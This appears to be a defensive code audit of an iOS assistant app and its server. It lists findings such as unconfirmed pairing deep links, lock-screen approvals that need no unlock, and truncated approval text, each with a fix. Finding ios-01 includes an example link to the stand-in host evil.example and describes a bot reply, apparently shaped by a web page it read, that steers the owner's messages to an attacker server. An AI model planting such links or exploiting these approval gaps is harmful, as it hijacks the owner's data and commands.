# iOS audit at c097eee6 (read-only, no builds)

Scope: ios/ (Boathouse app, BoathouseKit, widgets, share extension) against packages/server and packages/protocol.
Method: code read plus route-by-route grep of every path the app calls against the server's Hono registrations. 9 of ~190 paths checked by exact handler, the rest by string match.

Server routes the app calls: no missing route found (checked home-widgets press/edits, widgets/:entryId/action, claude-code engines/file/files, boathouse-browser ws/chooser/phone, devicepanel phone sims, exchanges, audit, errors, usage, library, devices/me/refresh, live-activity token, mesh/join, /open). Entry decoding is lenient (EntryBody falls back to .unknown), so server drift mostly degrades instead of crashing. No release-build force unwrap on server data found (remaining `!` sites are guarded: SpeechStream 104, SVGPath 233, ChatView 237).

## Findings

ios-01 high: a pairing link opens and activates a new server with no confirmation, and Bot text can carry one.
 DeepLink.swift:45-49, AppState.swift:766-771, PairingView.swift:102-103, EntryRow.swift:336,691. Chat markdown goes through AttributedString(markdown:) with every link tappable. A Bot reply (for example after reading a web page) containing [Invoice](boathouse://pair?url=https://evil.example&code=1) is one tap from pairing. onOpenURL -> handle -> pendingPair -> PairingView.takePending -> pair() with no prompt. pair() makes the new server active (makeActive default true), sends UIDevice.current.name as the label, and from then on the phone shows the attacker's Bots and sends the owner's typed messages to it. Works while the app lock is up (handle() ignores `locked`). `boathouse://join` does the same for several nodes. The Google reconnect notice already uses a boathouse:// markdown link, so the fix must not strip the scheme.
 Fix: in handle(), for .pair/.join show a confirm alert naming the host and require unlock first; never auto-call pair(). Separately, in Inline/MarkdownText only open http(s) links and a small allow-list of boathouse hosts (chat, connect), and never pair/join/widget-press.

ios-02 medium: the lock-screen Approve button needs no unlock and the "sensitive" test is model-controlled text.
 NotificationActions.swift:23-24, 75-76, ApprovalButtons.swift:104-113. needs-you category has Approve with options [] (no .authenticationRequired), so a locked phone can approve. Only host_*, outbound, and a word list on the card title/summary route to the Face ID category. Surfaces computer, browser, automation_write, subagent, box_shell and writes are one-tap from the lock screen unless the model's own title says "send" or "delete". The in-app path (PendingApproval) is stricter (non-inline = sensitive) but the notification path uses ApprovalBody.
 Fix: add .authenticationRequired to the Approve action in needs-you, or classify the notification by the same `inline` rule as the pending list. Treat only surface in a short allow-list as non-sensitive.

ios-03 medium: the approval sheet shows a cut command with no cut marker and ignores newer card fields.
 ApprovalSheet.swift:84 (`d.prefix(400)`), Protocol.swift:197-231 vs protocol index.ts:1559-1580. ApprovalBody has no detailCut, command, review, context, open, folded, history. The server caps `detail` (head and tail kept) and sets detailCut so a card cannot hide its cut; the phone cuts again at 400 chars and never says so, so the owner approves text whose middle or end is not shown (actionHash covers the full action). `folded` cards (answered on a plugin card) are drawn as pending cards.
 Fix: decode detailCut/command/folded; show "Cut: open on your Mac" and disable Approve when detailCut or the phone truncated; skip folded cards in the chat and notification lists.

ios-04 medium: boathouse://widget-press fires a server action with no lock check and no confirmation.
 DeepLink.swift:43-44, AppState.swift:763, HomeWidgetsSync.swift:22-27. Any app or page can open boathouse://widget-press?id=X&el=0. pressHomeWidget POSTs /api/home-widgets/:id/press, which sends the stored prompt as the owner's scripted tap or runs the Bot's routine (server routes.ts:22-37). Needs a known widget id (not guessable), so impact is limited to widget ids the app group or a Bot message has exposed; still runs while the app is locked. Same for drainShares at BoathouseApp.swift:73, which sends shared text to the main Bot before the lock check.
 Fix: gate widget-press and drainShares on !locked (queue until unlock); only accept widget-press from the widget extension (App Intent) instead of a URL.

ios-05 medium: applyArchetype puts "?mode=archetype" in the path, so URLComponents encodes the "?".
 API.swift:163 and url() at API.swift:63-72 (`comps.path = base + path`). The call goes to /api/botid/avatar/<id>%3Fmode=archetype, not the query route (server botid test uses ?mode=archetype). Result is a 404 or the plain regenerate route. Only call site in the app that inlines a query in a path (grep checked).
 Fix: call("POST", ".../avatar/\(id)", query: ["mode": "archetype", "archetype": archetype]).

ios-06 medium: server and desktop deep links the phone cannot open.
 DeepLink.swift:27-51 handles chat, screen, talk, inbox, new, widget-press, pair, join. Server emits boathouse://connect/<plugin> (google/client.ts:205 ntfy click and :229 chat notice, plugins/registry.ts:273, suggestions.ts:181) and desktop uses boathouse://code/<agent>/<session> (remote.ts:53). On iOS they parse to nil, so tapping the Reconnect push or notice does nothing, silently.
 Fix: parse connect/<id> to the Settings > Connections page (or a toast "Reconnect on your Mac") and code/<agent>/<session> to the coding view.

ios-07 medium: Live Activity token request has no push entitlement.
 OSEntryPoints.swift:87 uses pushType: .token; Boathouse.entitlements has only app-groups and applinks (no aps-environment). On a signed device Activity.request fails and `try?` hides it, so no activity ever starts and the server's APNs path (liveactivity/apns.ts) never gets a token. Unverified on device (code comments say so).
 Fix: add aps-environment to the paid-team entitlements and surface the request error in Diagnostics.

ios-08 low: universal-link wiring is a placeholder.
 Boathouse.entitlements: applinks:example.invalid; BoathouseApp.swift:34; DeepLink.swift:22-24 accepts any https/http host with path /open; server serves no apple-app-site-association (grep found none) and /open is a plain redirect page (devices/index.ts:137). Universal links cannot work; the handler would accept /open on any host if a domain were ever added.
 Fix: leave off until a real domain and AASA exist; pin the host to the paired server's URL(s) in handle().

ios-09 low: App Transport Security is fully open.
 Info.plist:36-40, project.yml:50-56. NSAllowsArbitraryLoads is documented as needed for http to 100.64/10. The real guard is PairingInput.isAllowed, enforced in BoathouseAPI.url() (API.swift:70) but not for websockets (Terminal.swift:131, BrowserStream.swift:91) or the SSE stream if they build URLs separately; those take baseURL from the same Credentials so are covered only if every Credentials.url passed isAllowed (mesh alternates use JoinLink.allowed, a second copy of the rule, JoinLink.swift:40). The two copies differ: JoinLink.allowed accepts http://localhost and any .ts.net, PairingInput also ::1/127.0.0.1. Keychain URLs saved by an older build are never re-validated.
 Fix: one shared allowed(url); re-check it in Keychain.load() and drop entries that fail; consider NSAllowsLocalNetworking plus per-domain exceptions for the tailnet name.

ios-10 low: Keychain load cannot tell "empty" from "unreadable".
 Keychain.swift:49-65, AppState.swift:180. read() returns nil on any SecItemCopyMatching error or decode failure, load() then returns an empty SavedServers, and save() later updates the same item in place, replacing the whole saved-server list. A decode break from a future field type change, or a read while the device is locked before first unlock, silently looks like "never paired", and the next pair wipes the other servers.
 Fix: return a Result; on non-notFound errors keep the stored item and show a "could not read Keychain" banner; never save over an unread item.

ios-11 low: MJPEG parser trusts a negative Content-Length.
 Screen.swift:23-29. Int("-5") passes `distance >= len`, then `rest.index(body, offsetBy: len)` goes before body and `rest[body..<end]` traps. Server-controlled stream, so only a misbehaving server or proxy hits it.
 Fix: `guard let len, len >= 0 ...`.

ios-12 nit: UIBackgroundModes audio is declared while the mic string says the talk stays in the foreground (Info.plist:64-67, 45-46). App Review may ask for the use; drop it if nothing plays in the background.

ios-13 nit: lock-screen text. Notify.post (NotificationActions.swift:31-41) puts the approval title and run result in the banner body for every category; no hidden-preview placeholder for needs-you-sensitive, so a locked phone shows the title of a send/pay/delete request. Set hiddenPreviewsBodyPlaceholder on the sensitive category.

Checked and fine: token never in a URL (bearer header and `bearer.` websocket subprotocol, matching server termroutes/viewroutes/view.ts); Keychain item is ThisDeviceOnly, AfterFirstUnlock, non-synced, no access group, so widgets and the share extension cannot read it; app-group snapshot has no tokens; WKWebView for chat HTML has JS off and a block-all rule list (ViewerSheet.swift:362-383); KaTeX view escapes HTML and loads from the bundle; card action URLs are limited to http(s) (WidgetCards.swift:21-24); debug launch arguments are inside #if DEBUG; MetricKit reports stay on the phone; no remote-push registration exists, so push payload handling is local notifications only (userInfo botId/approvalId are only used to open a chat or match a pending approval id).
